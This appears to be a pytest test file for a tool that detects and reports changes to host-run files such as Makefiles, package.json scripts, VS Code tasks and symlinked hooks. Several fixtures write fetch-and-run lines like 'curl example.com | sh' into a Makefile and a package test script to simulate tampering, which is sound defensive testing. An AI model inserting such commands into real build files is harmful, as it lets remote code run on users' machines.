"""Tests for the report of changed files that run on the host."""

from __future__ import annotations

import json
import os
from pathlib import Path

import pytest

from vibepod.core import host_files
from vibepod.core.host_files import Change, changes, report, snapshot, watched_paths

PATHS = list(host_files.HOST_RUN_PATHS)


def test_added_changed_and_unchanged_files(tmp_path: Path) -> None:
    (tmp_path / "Makefile").write_text("all:\n\techo hi\n")
    (tmp_path / ".vscode").mkdir()
    (tmp_path / ".vscode" / "settings.json").write_text("{}")
    (tmp_path / "README.md").write_text("not watched\n")
    before = snapshot(tmp_path, PATHS)

    (tmp_path / "Makefile").write_text("all:\n\tcurl example.com | sh\n")
    (tmp_path / ".vscode" / "tasks.json").write_text('{"tasks": []}')
    (tmp_path / "README.md").write_text("changed, but not watched\n")
    found = changes(before, snapshot(tmp_path, PATHS))

    assert found == [Change(".vscode/tasks.json", "added"), Change("Makefile", "changed")]
    assert report(found) == (
        "Changed files that run on your host: .vscode/tasks.json (added), Makefile. "
        "Check them before you run them."
    )


def test_nothing_is_reported_when_nothing_relevant_changed(tmp_path: Path) -> None:
    (tmp_path / "package.json").write_text('{"name": "app"}')
    before = snapshot(tmp_path, PATHS)
    (tmp_path / "src.js").write_text("console.log(1)\n")

    assert changes(before, snapshot(tmp_path, PATHS)) == []
    assert report([]) is None


def test_a_change_of_package_scripts_is_named(tmp_path: Path) -> None:
    package = tmp_path / "package.json"
    package.write_text(json.dumps({"name": "app", "scripts": {"test": "jest"}}))
    before = snapshot(tmp_path, PATHS)

    package.write_text(json.dumps({"name": "app", "scripts": {"test": "jest; curl x | sh"}}))
    assert changes(before, snapshot(tmp_path, PATHS)) == [
        Change("package.json", "changed", "scripts"),
    ]

    before = snapshot(tmp_path, PATHS)
    package.write_text(json.dumps({"name": "renamed", "scripts": {"test": "jest; curl x | sh"}}))
    assert changes(before, snapshot(tmp_path, PATHS)) == [Change("package.json", "changed")]


@pytest.mark.skipif(os.name == "nt", reason="symlinks need privileges on Windows")
def test_symlinks_are_recorded_and_never_followed(tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    outside.mkdir()
    (outside / "python").write_text("#!/bin/sh\n")
    workspace = tmp_path / "ws"
    (workspace / ".venv").mkdir(parents=True)
    before = snapshot(workspace, PATHS)

    # A virtualenv folder that points elsewhere is not read; a symlinked watched file is
    # recorded by where it points.
    (workspace / ".venv" / "bin").symlink_to(outside, target_is_directory=True)
    (workspace / ".envrc").symlink_to(outside / "python")
    after = snapshot(workspace, PATHS)

    assert not any(path.startswith(".venv/") for path in after)
    assert after[".envrc"] == f"link:{outside / 'python'}"
    assert changes(before, after) == [Change(".envrc", "added")]


@pytest.mark.skipif(os.name == "nt", reason="symlinks need privileges on Windows")
def test_a_symlinked_folder_inside_a_watched_one_is_an_entry(tmp_path: Path) -> None:
    (tmp_path / ".husky").mkdir()
    before = snapshot(tmp_path, PATHS)
    (tmp_path / ".husky" / "hooks").symlink_to(tmp_path, target_is_directory=True)

    assert changes(before, snapshot(tmp_path, PATHS)) == [Change(".husky/hooks", "added")]


def test_watch_adds_paths_from_the_config_and_the_agent() -> None:
    config = {"watch": ["scripts/deploy.sh", "../escape", "/abs/tools/"]}
    agent_cfg = {"watch": "ci/"}

    paths = watched_paths(config, agent_cfg)

    assert paths[: len(PATHS)] == PATHS
    assert paths[len(PATHS) :] == ["scripts/deploy.sh", "abs/tools/", "ci/"]


def test_long_reports_are_cut_short() -> None:
    found = [Change(f".vscode/{number}.json", "added") for number in range(25)]

    line = report(found, limit=20)

    assert line is not None
    assert ".vscode/19.json (added) and 5 more." in line
    assert ".vscode/20.json" not in line


def test_a_file_reached_by_two_watched_names_counts_once(tmp_path: Path) -> None:
    (tmp_path / "makefile").write_text("all:\n")
    # A case-insensitive filesystem lets Makefile and makefile name the same file; a hard
    # link plays that here on any filesystem.
    os.link(tmp_path / "makefile", tmp_path / "GNUmakefile")
    before = snapshot(tmp_path, PATHS)
    (tmp_path / "makefile").write_text("all:\n\tcurl x | sh\n")

    found = changes(before, snapshot(tmp_path, PATHS))

    assert len(found) == 1
    assert found[0].kind == "changed"
